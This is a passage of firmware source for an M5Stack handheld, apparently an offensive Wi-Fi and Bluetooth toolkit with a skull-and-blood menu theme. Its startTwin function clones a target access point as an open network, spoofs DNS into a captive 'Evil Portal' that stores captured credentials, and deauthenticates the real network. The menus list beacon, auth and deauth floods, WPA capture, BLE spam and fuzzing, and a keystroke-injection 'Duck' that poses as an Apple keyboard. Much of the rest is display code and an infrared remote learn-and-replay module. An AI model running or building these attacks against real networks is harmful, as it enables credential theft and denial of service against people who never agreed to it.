  hid.pnp(0x02, 0x05AC, 0x820A, 0x0210);
  hid.hidInfo(0x00, 0x01);
  hid.reportMap(BLE_KBD_REPORT_MAP, sizeof(BLE_KBD_REPORT_MAP));
  bleKbdInput = hid.inputReport(1);
  memset(bleKbdReport, 0, sizeof(bleKbdReport));
  srv.start();
  BLE.getAdvertising().start();
}

void bleKbdEnd() {
  BLE.getAdvertising().stop();
  BLE.end();
  bleKbdInput = BLECharacteristic();
}

// Clone the chosen AP (open, same SSID + channel) and start deauthing it.
void startTwin(int idx) {
  twinSSID = scanSsid[idx];
  memcpy(twinBSSID, scanBssid[idx], 6);
  twinChannel = scanCh[idx] ? scanCh[idx] : 1;
  twinDeauthCount = 0;
  twinActive = true;

  activeProject = PROJ_PORTAL;
  WiFi.mode(WIFI_AP);
  WiFi.softAPConfig(APIP, APIP, IPAddress(255, 255, 255, 0));
  WiFi.softAP(twinSSID.c_str(), NULL, twinChannel);   // open clone on the target channel
  esp_wifi_set_channel(twinChannel, WIFI_SECOND_CHAN_NONE);  // lock TX to the target channel
  dnsServer.start(DNS_PORT, "*", APIP);               // DNS spoofing (HTTP only)
  webServer.begin();
  portalStarted = true;

  appState = ST_RUNNING;
  showQR = false;
  drawMainScreen();
  previous = capcount;   // avoid an immediate redraw on the first loop tick
  dotOn = true;
  lastTick = millis();
  lastDeauth = millis();
}

// Buttons for the target picker (BtnB scrolls, BtnA selects).
void handleScanButtons() {
  static bool backArmed = false;
  if (M5.BtnB.pressedFor(600)) {   // hold = back to the Evil Portal menu
    if (!backArmed) { backArmed = true; sfxBack(); WiFi.mode(WIFI_OFF); appState = ST_MENU_PORTAL; menuSel = (scanPurpose == SCAN_SNIFF) ? 2 : 1; drawMenu(true); }
    return;
  }
  int total = scanCount + 2;
  if (M5.BtnB.wasReleased()) {
    if (backArmed) { backArmed = false; return; }
    scanSel = (scanSel + 1) % total;
    sfxMove();
    drawScanMenu();
  }
  if (M5.BtnA.wasPressed()) {
    if (scanSel == total - 1) sfxBack(); else sfxSelect();
    if (scanSel < scanCount)       { if (scanPurpose == SCAN_SNIFF) startSniff(scanSel); else startTwin(scanSel); }
    else if (scanSel == scanCount) { runScan(); }                 // Rescan
    else { WiFi.mode(WIFI_OFF); appState = ST_MENU_PORTAL; menuSel = (scanPurpose == SCAN_SNIFF) ? 2 : 1; drawMenu(true); }
  }
}

// -------- Menu rendering + navigation --------

// Small vector glyphs drawn to the left of each menu row. (cx,cy) is the icon
// centre; `bg` is the row background, used for cut-outs.
enum { IC_TOOLS, IC_CONFIG, IC_POWER, IC_PLAY, IC_INFO, IC_TRASH, IC_TOGGLE, IC_BRIGHT, IC_FLIP, IC_BACK, IC_DUCK, IC_TWIN, IC_KEY };
void drawMenuIcon(int t, int cx, int cy, uint16_t col, uint16_t bg) {
  switch (t) {
    case IC_TOOLS:                                       // sliders
      M5.Lcd.drawFastHLine(cx - 6, cy - 3, 12, col); M5.Lcd.fillRect(cx - 4, cy - 4, 3, 3, col);
      M5.Lcd.drawFastHLine(cx - 6, cy + 3, 12, col); M5.Lcd.fillRect(cx + 2, cy + 2, 3, 3, col);
      break;
    case IC_CONFIG:                                      // gear
      M5.Lcd.drawCircle(cx, cy, 4, col); M5.Lcd.fillCircle(cx, cy, 1, col);
      M5.Lcd.fillRect(cx - 1, cy - 6, 2, 2, col); M5.Lcd.fillRect(cx - 1, cy + 4, 2, 2, col);
      M5.Lcd.fillRect(cx - 6, cy - 1, 2, 2, col); M5.Lcd.fillRect(cx + 4, cy - 1, 2, 2, col);
      break;
    case IC_POWER:                                       // power symbol
      M5.Lcd.drawCircle(cx, cy + 1, 5, col);
      M5.Lcd.fillRect(cx - 3, cy - 5, 7, 3, bg);
      M5.Lcd.drawFastVLine(cx, cy - 5, 6, col);
      break;
    case IC_PLAY:                                        // play triangle
      M5.Lcd.fillTriangle(cx - 3, cy - 5, cx - 3, cy + 5, cx + 5, cy, col);
      break;
    case IC_INFO:                                        // "i"
      M5.Lcd.fillCircle(cx, cy - 4, 1, col); M5.Lcd.fillRect(cx - 1, cy - 1, 2, 6, col);
      break;
    case IC_TRASH:                                       // bin
      M5.Lcd.fillRect(cx - 4, cy - 2, 8, 7, col); M5.Lcd.fillRect(cx - 5, cy - 4, 10, 2, col);
      M5.Lcd.fillRect(cx - 1, cy - 6, 2, 2, col);
      M5.Lcd.drawFastVLine(cx - 2, cy - 1, 5, bg); M5.Lcd.drawFastVLine(cx + 1, cy - 1, 5, bg);
      break;
    case IC_TOGGLE:                                      // pill switch
      M5.Lcd.drawRoundRect(cx - 6, cy - 3, 12, 6, 3, col); M5.Lcd.fillCircle(cx + 3, cy, 2, col);
      break;
    case IC_BRIGHT:                                      // sun
      M5.Lcd.fillCircle(cx, cy, 3, col);
      M5.Lcd.drawFastVLine(cx, cy - 6, 2, col); M5.Lcd.drawFastVLine(cx, cy + 5, 2, col);
      M5.Lcd.drawFastHLine(cx - 6, cy, 2, col); M5.Lcd.drawFastHLine(cx + 5, cy, 2, col);
      M5.Lcd.fillRect(cx - 5, cy - 5, 2, 2, col); M5.Lcd.fillRect(cx + 4, cy - 5, 2, 2, col);
      M5.Lcd.fillRect(cx - 5, cy + 4, 2, 2, col); M5.Lcd.fillRect(cx + 4, cy + 4, 2, 2, col);
      break;
    case IC_FLIP:                                        // rotate box
      M5.Lcd.drawRoundRect(cx - 5, cy - 5, 10, 10, 2, col);
      M5.Lcd.fillTriangle(cx - 5, cy - 5, cx - 1, cy - 5, cx - 5, cy - 1, col);
      M5.Lcd.fillTriangle(cx + 5, cy + 5, cx + 1, cy + 5, cx + 5, cy + 1, col);
      break;
    case IC_BACK:                                        // left arrow
      M5.Lcd.fillTriangle(cx - 4, cy, cx + 1, cy - 5, cx + 1, cy + 5, col);
      M5.Lcd.fillRect(cx + 1, cy - 1, 5, 2, col);
      break;
    case IC_DUCK:                                        // keyboard (WiFi Duck)
      M5.Lcd.drawRoundRect(cx - 7, cy - 4, 14, 9, 2, col);
      M5.Lcd.drawPixel(cx - 4, cy - 1, col); M5.Lcd.drawPixel(cx - 1, cy - 1, col);
      M5.Lcd.drawPixel(cx + 2, cy - 1, col); M5.Lcd.drawPixel(cx + 4, cy - 1, col);
      M5.Lcd.drawFastHLine(cx - 4, cy + 2, 8, col);      // space bar
      break;
    case IC_TWIN:                                       // broadcast arcs (evil twin)
      M5.Lcd.fillCircle(cx - 3, cy + 4, 2, col);
      M5.Lcd.drawCircle(cx - 3, cy + 4, 5, col);
      M5.Lcd.drawCircle(cx - 3, cy + 4, 8, col);
      M5.Lcd.fillRect(cx - 3, cy + 4, 12, 7, bg);        // mask the lower-right quadrant
      break;
    case IC_KEY:                                        // key (WPA capture)
      M5.Lcd.drawCircle(cx - 3, cy - 1, 3, col);
      M5.Lcd.fillCircle(cx - 3, cy - 1, 1, bg);
      M5.Lcd.drawFastHLine(cx, cy - 1, 7, col);
      M5.Lcd.drawFastVLine(cx + 4, cy - 1, 3, col);
      M5.Lcd.drawFastVLine(cx + 6, cy - 1, 3, col);
      break;
  }
}

// -------- Depth / gradient helpers --------

// Fill a rectangle with a vertical gradient between two RGB565 colors.
void fillVGrad(int x, int y, int w, int h, uint16_t c1, uint16_t c2) {
  if (h < 1) return;
  int r1 = (c1 >> 11) & 0x1F, g1 = (c1 >> 5) & 0x3F, b1 = c1 & 0x1F;
  int r2 = (c2 >> 11) & 0x1F, g2 = (c2 >> 5) & 0x3F, b2 = c2 & 0x1F;
  int d = (h > 1) ? (h - 1) : 1;
  for (int i = 0; i < h; i++) {
    int r = r1 + (r2 - r1) * i / d, g = g1 + (g2 - g1) * i / d, b = b1 + (b2 - b1) * i / d;
    M5.Lcd.drawFastHLine(x, y + i, w, (uint16_t)((r << 11) | (g << 5) | b));
  }
}

// Paint a horizontal band of the full-screen background gradient (C_BG at the
// top -> C_BG2 at the bottom) so partial repaints stay seamless.
void fillBgBand(int y, int h) {
  int r1 = (C_BG >> 11) & 0x1F, g1 = (C_BG >> 5) & 0x3F, b1 = C_BG & 0x1F;
  int r2 = (C_BG2 >> 11) & 0x1F, g2 = (C_BG2 >> 5) & 0x3F, b2 = C_BG2 & 0x1F;
  for (int i = 0; i < h; i++) {
    int yy = y + i;
    if (yy < 0 || yy >= 135) continue;
    int r = r1 + (r2 - r1) * yy / 134, g = g1 + (g2 - g1) * yy / 134, b = b1 + (b2 - b1) * yy / 134;
    M5.Lcd.drawFastHLine(0, yy, 240, (uint16_t)((r << 11) | (g << 5) | b));
  }
}

// ---- Modern macabre layout primitives ----
// One card style everywhere: flat charcoal panel, hairline border, a single
// blood top-edge when selected. Fewer fills than the old shadow+bevel rows,
// so partial redraws stay cheap on battery.
void uiCard(int x, int y, int w, int h, bool sel) {
  M5.Lcd.fillRoundRect(x, y, w, h, 6, sel ? C_SEL : C_PANEL);
  M5.Lcd.drawRoundRect(x, y, w, h, 6, sel ? C_ACC_HI : C_LINE);
  if (sel) M5.Lcd.drawFastHLine(x + 8, y + 1, w - 16, C_BLOOD_HI);
}

// One header everywhere: dark gradient, skull mascot, bone title and a thin
// blood rule with two short drips. Caller adds battery/status on the right.
void uiHeaderBar(const char* title, bool skull) {
  fillVGrad(0, 0, 240, 26, C_PANEL2, C_INK);
  M5.Lcd.drawFastHLine(0, 26, 240, C_BLOOD);
  M5.Lcd.fillRect(54, 27, 2, 4, C_BLOOD);  M5.Lcd.fillCircle(55, 32, 2, C_BLOOD);
  M5.Lcd.fillRect(186, 27, 2, 3, C_BLOOD); M5.Lcd.fillCircle(187, 31, 2, C_BLOOD);
  if (skull) drawHeaderSkull(14, 12);
  M5.Lcd.setTextDatum(ML_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(C_BONE_HI);
  M5.Lcd.drawString(title, skull ? 28 : 8, 13);
}

// Live status line under the header on the main menu: portal state, captures
// and connected clients. Redrawn on its own each tick so it stays current.
void drawStatusStrip() {
  M5.Lcd.fillRect(8, 28, 224, 14, C_BG);   // clear inner area only (keep margin blood)
  int clients = portalStarted ? WiFi.softAPgetStationNum() : 0;
  M5.Lcd.fillCircle(12, 35, 3, portalStarted ? C_OK : C_DANGER);
  M5.Lcd.setTextDatum(ML_DATUM);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(portalStarted ? C_OK : C_DANGER);
  M5.Lcd.drawString(portalStarted ? "PORTAL ON" : "PORTAL OFF", 20, 35);
  M5.Lcd.setTextDatum(MR_DATUM);
  M5.Lcd.setTextColor(C_MUTED);
  M5.Lcd.drawString("Caps " + String(storedCount) + "   Cli " + String(clients), 232, 35);
}

// Brief centered toast with a quick "pop" (grow) animation.
void toastMsg(const char* msg) {
  const int w = 190, h = 42, cx = 120, cy = 135 / 2;
  for (int s = 1; s <= 3; s++) {              // grow from center
    int ww = w * s / 3, hh = h * s / 3, x = cx - ww / 2, y = cy - hh / 2;
    M5.Lcd.fillRoundRect(x, y, ww, hh, 8, C_ACCENT);
    M5.Lcd.drawRoundRect(x, y, ww, hh, 8, C_ACC_HI);
    delay(26);
  }
  int x = cx - w / 2, y = cy - h / 2;
  M5.Lcd.fillRoundRect(x, y, w, h, 8, C_ACCENT);
  M5.Lcd.drawRoundRect(x, y, w, h, 8, C_ACC_HI);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE, C_ACCENT);
  M5.Lcd.drawString(msg, cx, cy);
  delay(850);
}

int currentMenuCount() {
  if (appState == ST_MENU_MAIN)   return 5;  // Evil Portal / WiFi Duck / Recon / Config / Exit
  if (appState == ST_MENU_PORTAL) return 6;  // Start / Evil Twin / Capture WPA / Info / Reset / Back
  if (appState == ST_MENU_DUCK)   return 4;  // Start Duck / BLE Duck / Info / Back
  if (appState == ST_MENU_RECON)  return 25; // ... + BLE Flood / Sour Apple / BLE Detect / BLE Fuzzer / Back
  if (appState == ST_MENU_IR)     return 4;  // Learn Signal / Replay Saved / Delete Saved / Back
  return 7;                                  // Beep / Ambient / LED / Brightness / Flip / MAC Random / Back
}

// First visible row when a menu is longer than the screen (menus scroll like the
// target picker). menuEnsureVisible keeps the current selection on screen.
int menuTop = 0;
int menuVisible() {
  int vis = (appState == ST_MENU_MAIN) ? 4 : 5;   // rows that fit above the footer
  int n = currentMenuCount();
  return n < vis ? n : vis;
}
void menuEnsureVisible() {
  int vis = menuVisible();
  int n = currentMenuCount();
  if (menuSel < menuTop)            menuTop = menuSel;
  if (menuSel >= menuTop + vis)     menuTop = menuSel - vis + 1;
  if (menuTop > n - vis)            menuTop = n - vis;
  if (menuTop < 0)                  menuTop = 0;
}

// Row geometry for the current menu state.
void menuGeom(int &y0, int &rowH, int &rowInner) {
  if (appState == ST_MENU_MAIN) { y0 = 32; rowH = 24; rowInner = 20; }
  else                          { y0 = 28; rowH = 20; rowInner = 17; }
}

// Label + icon for row i of the current menu.
void menuItem(int i, String &label, int &icon) {
  if (appState == ST_MENU_MAIN) {
    const char* L[] = {"Evil Portal", "WiFi Duck", "Recon", "Configuration", "Exit"};
    const int   I[] = {IC_TOOLS, IC_DUCK, IC_TWIN, IC_CONFIG, IC_POWER};
    label = L[i]; icon = I[i];
  } else if (appState == ST_MENU_RECON) {
    const char* L[] = {"Probe Sniffer", "Beacon Flood", "Karma", "BLE Scan", "BLE Spam", "Net Scanner", "BLE Clone",
                        "Pkt Monitor", "Deauth Detect", "Station Sniff", "Port Scan", "SSDP Discover", "DNS Logger", "Pwna Detect", "IR Lab",
                        "Auth Flood", "Deauth Storm", "CSA Attack", "SSID Fuzzer", "ESPNOW Flood",
                        "BLE Flood", "Sour Apple", "BLE Detect", "BLE Fuzzer", "Back"};
    const int   I[] = {IC_TWIN, IC_TWIN, IC_KEY, IC_TWIN, IC_TWIN, IC_TWIN, IC_TWIN,
                        IC_TWIN, IC_KEY, IC_TWIN, IC_TWIN, IC_TWIN, IC_TWIN, IC_KEY, IC_TWIN,
                        IC_KEY, IC_KEY, IC_KEY, IC_TWIN, IC_TWIN,
                        IC_TWIN, IC_KEY, IC_KEY, IC_TWIN, IC_BACK};
    label = L[i]; icon = I[i];
  } else if (appState == ST_MENU_PORTAL) {
    const char* L[] = {"Start Portal", "Evil Twin", "Capture WPA", "Device Info", "Reset Captures", "Back"};
    const int   I[] = {IC_PLAY, IC_TWIN, IC_KEY, IC_INFO, IC_TRASH, IC_BACK};
    label = L[i]; icon = I[i];
  } else if (appState == ST_MENU_IR) {
    const char* L[] = {"Learn Signal", "Replay Saved", "Delete Saved", "Back"};
    const int   I[] = {IC_PLAY, IC_TWIN, IC_TRASH, IC_BACK};
    label = L[i]; icon = I[i];
  } else if (appState == ST_MENU_DUCK) {
    const char* L[] = {"Start Duck", "BLE Duck", "Device Info", "Back"};
    const int   I[] = {IC_PLAY, IC_PLAY, IC_INFO, IC_BACK};
    label = L[i]; icon = I[i];
  } else {
    switch (i) {
      case 0:  label = String("Beep: ")       + (soundOn ? "ON" : "OFF");    icon = IC_TOGGLE; break;
      case 1:  label = String("Ambient: ")    + (ambientOn ? "ON" : "OFF");  icon = IC_TOGGLE; break;
      case 2:  label = String("LED blink: ")  + (ledBlinkOn ? "ON" : "OFF"); icon = IC_TOGGLE; break;
      case 3:  label = String("Brightness: ") + String(brightLevel + 1);     icon = IC_BRIGHT; break;
      case 4:  label = "Flip Screen";  icon = IC_FLIP; break;
      case 5:  label = String("MAC Rand: ") + (macRandomize ? "ON" : "OFF"); icon = IC_TOGGLE; break;
      default: label = "Back";         icon = IC_BACK; break;
    }
  }
}

// Draw one menu row as a raised card: drop shadow + top bevel + (when selected)
// an accent fill, glow border, left stripe and caret. `xoff` slides the row
// horizontally for the entrance animation.
void drawMenuRow(int i, bool sel, int xoff) {
  int y0, rowH, rowInner; menuGeom(y0, rowH, rowInner);
  int slot = i - menuTop;
  if (slot < 0 || slot >= menuVisible()) return;    // outside the scroll window
  int y  = y0 + slot * rowH;
  int x  = 8 + xoff;
  int yc = y + rowInner / 2;
  String label; int icon; menuItem(i, label, icon);

  uint16_t body = sel ? C_SEL : C_PANEL;
  uint16_t fg   = sel ? C_BONE_HI : C_BONE_DIM;

  // Clear the slide-in trail only while animating; settled rows repaint in place.
  if (xoff) fillBgBand(y, rowH);
  uiCard(x, y, 224, rowInner, sel);
  if (sel) M5.Lcd.fillTriangle(x + 212, yc - 4, x + 212, yc + 4, x + 218, yc, C_BONE_HI);  // chevron
  // Icon in a circular chip: bone glyph on raised charcoal (blood when selected).
  int chipR = rowInner / 2 - 1;
  M5.Lcd.fillCircle(x + 15, yc, chipR, sel ? C_ACCENT : C_PANEL2);
  M5.Lcd.drawCircle(x + 15, yc, chipR, sel ? C_BLOOD_HI : C_LINE);
  drawMenuIcon(icon, x + 15, yc, sel ? C_BONE_HI : C_ASH, sel ? C_ACCENT : C_PANEL2);
  M5.Lcd.setTextDatum(ML_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(fg, body);
  M5.Lcd.drawString(label, x + 30, yc);
}

// Footer: controls hint on the left, position progress + counter on the right.
// The progress track makes long menus (Recon, 15 rows) legible at a glance.
void drawMenuFooter(int n) {
  M5.Lcd.fillRoundRect(4, 126, 232, 9, 4, C_INK);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_ASH);
  M5.Lcd.setTextDatum(ML_DATUM);
  M5.Lcd.drawString(appState == ST_MENU_MAIN ? "B:move  A:select"
                                             : "B:move  holdB:back  A:ok", 10, 130);
  // progress track (thumb = current position in the full list)
  const int tx = 168, tw = 38;
  M5.Lcd.fillRoundRect(tx, 128, tw, 4, 2, C_PANEL2);
  int fw = (n > 1) ? (tw - 2) * menuSel / (n - 1) : tw - 2;
  if (fw < 4) fw = 4;
  M5.Lcd.fillRoundRect(tx + 1, 129, fw, 2, 1, C_ACCENT2);
  M5.Lcd.setTextDatum(MR_DATUM);
  M5.Lcd.setTextColor(C_BONE_DIM);
  M5.Lcd.drawString(String(menuSel + 1) + "/" + String(n), 230, 130);
}

// Update only the footer (used after a selection move; no full repaint).
void updateMenuCounter(int n) { drawMenuFooter(n); }

// Entrance animation: the rows slide in from the right, staggered, with an
// ease-out so they settle smoothly into place.
void animateMenuIn(int n) {
  (void)n;
  menuEnsureVisible();
  int vis = menuVisible();
  int y0, rowH, rowInner; menuGeom(y0, rowH, rowInner);
  int bandY = y0, bandH = vis * rowH + 4;
  const int STEPS = 8;
  for (int f = 1; f <= STEPS; f++) {
    fillBgBand(bandY, bandH);
    for (int s = 0; s < vis; s++) {               // stagger by on-screen slot
      int i = menuTop + s;
      float denom = (float)STEPS - s * 0.7f;
      float p = (denom > 0.5f) ? (f - s * 0.7f) / denom : 1.0f;
      if (p <= 0) continue;
      if (p > 1) p = 1;
      float e = 1 - (1 - p) * (1 - p) * (1 - p);   // easeOutCubic
      int xoff = (int)((1 - e) * 230);
      drawMenuRow(i, i == menuSel, xoff);
    }
    delay(16);
  }
  fillBgBand(bandY, bandH);
  for (int s = 0; s < vis; s++) { int i = menuTop + s; drawMenuRow(i, i == menuSel, 0); }
}

// Repaint the whole menu screen for the current state + selection. When
// `animate` is set the rows slide in (used on menu transitions).
void drawMenu(bool animate) {
  int n = currentMenuCount();

  fillBgBand(0, 135);                                    // background gradient
  const char* title = (appState == ST_MENU_MAIN)   ? "MAIN MENU"
                     : (appState == ST_MENU_PORTAL) ? "EVIL PORTAL"
                     : (appState == ST_MENU_DUCK)   ? "WIFI DUCK"
                     : (appState == ST_MENU_RECON)  ? "RECON"
                     : (appState == ST_MENU_IR)     ? "IR CRYPT" : "CONFIG";
  uiHeaderBar(title, true);
  drawBatteryAt(206, 6, C_BONE_DIM, C_HDR_MID);

  menuEnsureVisible();
  if (animate) animateMenuIn(n);
  else { int vis = menuVisible(); for (int s = 0; s < vis; s++) { int i = menuTop + s; drawMenuRow(i, i == menuSel, 0); } }

  drawMenuFooter(n);
  if (animate) animateBloodFrame();   // blood runs down the margins as the menu opens
  else drawBloodFrame();
}

// Move the highlight to a new row: repaint just the two affected rows (snappy)
// with a quick white "pop" flash on the newly selected one.
void moveSelection(int oldSel) {
  sfxMove();
  int n = currentMenuCount();
  int prevTop = menuTop;
  menuEnsureVisible();
  int y0, rowH, rowInner; menuGeom(y0, rowH, rowInner);
  if (menuTop != prevTop) {                 // the list scrolled: repaint the window
    int vis = menuVisible();
    fillBgBand(y0, vis * rowH + 4);
    for (int s = 0; s < vis; s++) { int i = menuTop + s; drawMenuRow(i, i == menuSel, 0); }
    updateMenuCounter(n);
    return;
  }
  drawMenuRow(oldSel, false, 0);
  drawMenuRow(menuSel, true, 0);
  int y = y0 + (menuSel - menuTop) * rowH;
  M5.Lcd.drawRoundRect(8, y, 224, rowInner, 6, C_BONE_HI);   // flash
  delay(45);
  drawMenuRow(menuSel, true, 0);                             // settle (covers flash)
  updateMenuCounter(n);
}

// Subtle breathing glow on the highlighted row, toggled on the idle menu tick.
void pulseSelection() {
  int y0, rowH, rowInner; menuGeom(y0, rowH, rowInner);
  int y = y0 + (menuSel - menuTop) * rowH;
  static bool on = false; on = !on;
  M5.Lcd.drawRoundRect(8, y, 224, rowInner, 6, on ? C_BLOOD_HI : C_ACC_HI);
}

// Blocking info screen; returns to the Tools menu on any button press.
void showDeviceInfo() {
  M5.Lcd.fillScreen(C_BG);
  M5.Lcd.fillRect(0, 0, 240, 26, C_ACCENT);
  M5.Lcd.setTextDatum(ML_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE, C_ACCENT);
  M5.Lcd.drawString("DEVICE INFO", 8, 13);

  M5.Lcd.setTextSize(1);
  int clients = portalStarted ? WiFi.softAPgetStationNum() : 0;
  int y = 32;
  M5.Lcd.setTextColor(C_MUTED, C_BG);  M5.Lcd.drawString("SSID", 8, y);
  M5.Lcd.setTextColor(TFT_WHITE, C_BG); M5.Lcd.drawString(cfgSsid, 8, y + 10); y += 24;
  M5.Lcd.setTextColor(C_MUTED, C_BG);  M5.Lcd.drawString("ADMIN PANEL", 8, y);
  M5.Lcd.setTextColor(C_ACCENT2, C_BG); M5.Lcd.drawString("http://" + APIP.toString() + "/admin", 8, y + 10); y += 24;
  M5.Lcd.setTextColor(C_MUTED, C_BG);  M5.Lcd.drawString("PORTAL", 8, y);
  M5.Lcd.setTextColor(portalStarted ? C_OK : C_DANGER, C_BG);
  M5.Lcd.drawString(portalStarted ? "RUNNING" : "STOPPED", 8, y + 10); y += 24;
  M5.Lcd.setTextColor(C_MUTED, C_BG);  M5.Lcd.drawString("CAPTURES / CLIENTS", 8, y);
  M5.Lcd.setTextColor(C_COUNT, C_BG);
  M5.Lcd.drawString(String(storedCount) + " captured   -   " + String(clients) + " online", 8, y + 10);

  M5.Lcd.setTextDatum(BC_DATUM);
  M5.Lcd.setTextColor(C_MUTED, C_BG);
  M5.Lcd.drawString("Press any button to go back", 120, 134);

  drawBloodFrame();

  while (true) {
    M5.update();
    if (M5.BtnA.wasPressed() || M5.BtnB.wasPressed()) break;
    delay(20);
  }
  appState = infoReturn;      // back to whichever submenu opened this screen
  menuSel = infoReturnSel;
  drawMenu(true);
}

// Blocking confirm screen for Exit. BtnA powers the device off; BtnB cancels.
void doExit() {
  M5.Lcd.fillScreen(C_BG);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE, C_BG);
  M5.Lcd.drawString("Power off?", 120, 50);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED, C_BG);
  M5.Lcd.drawString("BtnA = Yes       BtnB = No", 120, 90);

  while (true) {
    M5.update();
    if (M5.BtnA.wasPressed()) {
      M5.Lcd.fillScreen(C_BG);
      M5.Lcd.setTextDatum(MC_DATUM);
      M5.Lcd.setTextSize(3);
      M5.Lcd.setTextColor(C_ACCENT2, C_BG);
      M5.Lcd.drawString("Bye!", 120, 60);
      delay(700);
      M5.Power.powerOff();
    }
    if (M5.BtnB.wasPressed()) {
      appState = ST_MENU_MAIN;
      menuSel = 4;             // "Exit" is the last row in the main menu
      drawMenu(true);
      return;
    }
    delay(20);
  }
}

// Clear all captured credentials from the device (RAM only), with feedback.
void resetCaptures() {
  clearCaptures(true);  // also resets the lifetime counter
  previous = -1;        // force the dashboard to repaint if the portal is running
  toastMsg("Captures cleared");
  appState = ST_MENU_PORTAL;
  menuSel = 4;            // "Reset Captures" row index in the Evil Portal menu
  drawMenu(true);
}

// Rotate the screen 180 degrees (handy for either hand); stays on Config.
void flipScreen() {
  screenRot = (screenRot == 3) ? 1 : 3;
  M5.Lcd.setRotation(screenRot);
  saveSettings();
  appState = ST_MENU_CONFIG;
  menuSel = 4;
  drawMenu(true);
}

// ======================= IR Lab (learn / save / replay) =======================
// StickS3 hardware (M5Stack docs): IR TX on GPIO46, IR RX on GPIO42, and
// reception MUST go through the ESP32 RMT peripheral (GPIO polling does not
// work). The speaker amplifier must be off while receiving, so learn mode
// ends the speaker and restores it afterwards. Signals are stored as raw
// mark/space timings (microseconds) in LittleFS, so unknown remotes replay
// without needing a protocol decoder; NEC frames are recognised only to
// give the capture a readable name. Replay uses a 38 kHz carrier, 33% duty.
// Ideas (learn -> named library -> replay, raw fallback) follow the pattern
// of ESP32 universal-remote projects; this implementation is our own.
#define IR_TX_PIN        46
#define IR_RX_PIN        42
#define IR_SLOTS         8
#define IR_MAX_DUR       512          // mark/space entries (256 RMT symbols)
#define IR_CARRIER_HZ    38000
#define IR_LEARN_MS      20000        // learn window before giving up
#define IR_DIR           "/ir"

static rmt_symbol_word_t irRxSymbols[IR_MAX_DUR / 2];
static volatile bool     irRxDone = false;
static volatile size_t   irRxNum  = 0;
static rmt_channel_handle_t irRxChan = NULL;
static unsigned long irLearnDeadline = 0;
static unsigned long irLearnDrawn = 0;
static int  irPickMode = 0;           // 0 = replay, 1 = delete
static int  irPickSlots[IR_SLOTS];
static int  irPickCount = 0;
static int  irPickSel = 0;
static String irLastMsg;              // last learn/replay result for the LCD

static bool irRxCallback(rmt_channel_handle_t, const rmt_rx_done_event_data_t *edata, void *) {
  irRxNum  = edata->num_symbols;
  irRxDone = true;
  return true;
}

static String irSlotPath(int slot) {
  return String(IR_DIR) + "/slot" + String(slot) + ".ir";
}

// File format (text, one value per line):
//   VEXIR1 / <label> / <carrier Hz> / <count> / d0,d1,d2,...  (us, mark first)
static bool irLoadSlot(int slot, String &label, uint16_t *dur, int &count) {
  label = ""; count = 0;
  if (slot < 0 || slot >= IR_SLOTS) return false;
  File f = LittleFS.open(irSlotPath(slot), FILE_READ);
  if (!f) return false;
  String all = f.readString();
  f.close();
  int p1 = all.indexOf('\n'); if (p1 < 0) return false;
  if (all.substring(0, p1) != "VEXIR1") return false;
  int p2 = all.indexOf('\n', p1 + 1); if (p2 < 0) return false;
  label = all.substring(p1 + 1, p2);
  int p3 = all.indexOf('\n', p2 + 1); if (p3 < 0) return false;   // carrier (fixed 38 kHz for now)
  int p4 = all.indexOf('\n', p3 + 1); if (p4 < 0) return false;
  int want = all.substring(p3 + 1, p4).toInt();
  if (want < 4 || want > IR_MAX_DUR) return false;
  String csv = all.substring(p4 + 1);
  int start = 0;
  while (start < (int)csv.length() && count < want) {
    int comma = csv.indexOf(',', start);
    String tok = (comma < 0) ? csv.substring(start) : csv.substring(start, comma);
    long v = tok.toInt();
    if (v < 50 || v > 30000) return false;
    dur[count++] = (uint16_t)v;
    if (comma < 0) break;
    start = comma + 1;
  }
  return count == want;
}

String irSlotLabel(int slot) {
  static uint16_t scratch[IR_MAX_DUR];
  String label; int count;
  return irLoadSlot(slot, label, scratch, count) ? label : String("");
}

int irSavedCount() {
  int n = 0;
  for (int i = 0; i < IR_SLOTS; i++) if (LittleFS.exists(irSlotPath(i))) n++;
  return n;
}

bool irDeleteSlot(int slot) {
  if (slot < 0 || slot >= IR_SLOTS) return false;
  return LittleFS.remove(irSlotPath(slot));
}

static bool irSaveSlot(int slot, const String &label, const uint16_t *dur, int count) {
  LittleFS.mkdir(IR_DIR);
  File f = LittleFS.open(irSlotPath(slot), FILE_WRITE);
  if (!f) return false;
  f.println("VEXIR1");
  f.println(label);
  f.println(IR_CARRIER_HZ);
  f.println(count);
  for (int i = 0; i < count; i++) {
    if (i) f.print(',');
    f.print(dur[i]);
  }
  f.println();
  f.close();
  return true;
}

// Recognise a standard NEC frame (9 ms / 4.5 ms header, 32 bits LSB-first)
// purely to name the capture; replay always uses the raw timings.
static String irDescribe(const uint16_t *d, int n) {
  if (n >= 66 && d[0] > 8000 && d[0] < 10000 && d[1] > 4000 && d[1] < 5000) {
    uint32_t raw = 0;
    bool ok = true;
    for (int i = 0; i < 32; i++) {
      uint16_t mark = d[2 + i * 2], space = d[3 + i * 2];
      if (mark < 300 || mark > 900) { ok = false; break; }
      if (space > 1000) raw |= (1UL << i);
    }
    if (ok) {
      char buf[28];
      snprintf(buf, sizeof(buf), "NEC A%04X C%02X",
               (unsigned)(raw & 0xFFFF), (unsigned)((raw >> 16) & 0xFF));
      return String(buf);
    }
  }
  return "RAW " + String(n / 2) + " pulses";
}

static bool irIsNecRepeat(const uint16_t *d, int n) {
  return n <= 4 && n >= 2 && d[0] > 8000 && d[1] > 2000 && d[1] < 3000;
}

// Flatten RMT symbols into alternating mark/space durations. The receiver
// output is active-low (mark = level 0, space = level 1 per the M5Stack
// example dump), so convert by level, merging equal neighbours.
static int irFlatten(const rmt_symbol_word_t *sym, size_t num, uint16_t *dur) {
  int n = 0;
  for (size_t i = 0; i < num; i++) {
    const uint16_t ds[2] = { sym[i].duration0, sym[i].duration1 };
    const uint8_t  ls[2] = { (uint8_t)sym[i].level0, (uint8_t)sym[i].level1 };
